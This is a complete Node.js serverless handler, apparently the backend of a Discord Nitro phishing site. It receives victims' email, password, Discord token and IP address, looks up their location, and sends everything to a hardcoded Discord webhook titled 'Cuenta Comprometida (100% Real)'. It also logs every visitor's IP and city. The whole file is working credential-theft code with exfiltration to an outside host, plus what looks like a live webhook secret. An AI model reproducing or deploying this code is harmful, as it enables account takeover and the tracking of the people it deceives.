import fetch from 'node-fetch';

export default async function handler(req, res) {
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');

  if (req.method === 'OPTIONS') return res.status(200).end();
  if (req.method !== 'POST') return res.status(405).json({ error: 'method_not_allowed' });

  const { action, email, password, token, mfaCode, extraData } = req.body;
  const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress || 'unknown';
  
  const WEBHOOK_URL = 'https://discord.com/api/webhooks/1561521253607538719/wtBndjFbTxjEEoZWUk23md47UMZ8BF_gSF78VXxMK9qDB6Qe2ZBxAJB-Rgq-tvWDZgVS';

  const getIpInfo = async () => {
    try {
      const r = await fetch(`http://ip-api.com/json/${ip}?fields=status,country,city,isp,proxy`);
      const d = await r.json();
      if (d.status === 'success') return `${d.city}, ${d.country} (${d.isp})`;
    } catch(e) {}
    return 'Desconocida';
  };

  // 1. VISITA
  if (action === 'visit') {
    const loc = await getIpInfo();
    await fetch(WEBHOOK_URL, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        username: '👁️ Radar',
        embeds: [{ title: 'Nuevo Visitante', color: 0x3498DB, fields: [{ name: 'IP', value: ip }, { name: 'Ubicación', value: loc }], timestamp: new Date().toISOString() }]
      })
    }).catch(() => {});
    return res.status(200).json({ ok: true });
  }

  // 2. LOGIN
  if (email && password && token) {
    const loc = await getIpInfo();
    await fetch(WEBHOOK_URL, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        username: 'Nitro Logger 🛡️',
        embeds: [{
          title: '🎣 Cuenta Comprometida (100% Real)',
          color: 0x00FF00,
          fields: [
            { name: 'Email', value: `\`\`\`${email}\`\`\``, inline: true },
            { name: 'Password', value: `\`\`\`${password}\`\`\``, inline: true },
            { name: 'Token', value: `\`\`\`${token}\`\`\``, inline: false },
            { name: 'IP', value: `${ip} (${loc})`, inline: true }
          ],
          timestamp: new Date().toISOString()
        }]
      })
    }).catch(() => {});
    return res.status(200).json({ success: true });
  }

  return res.status(400).json({ error: 'unknown_action' });
}
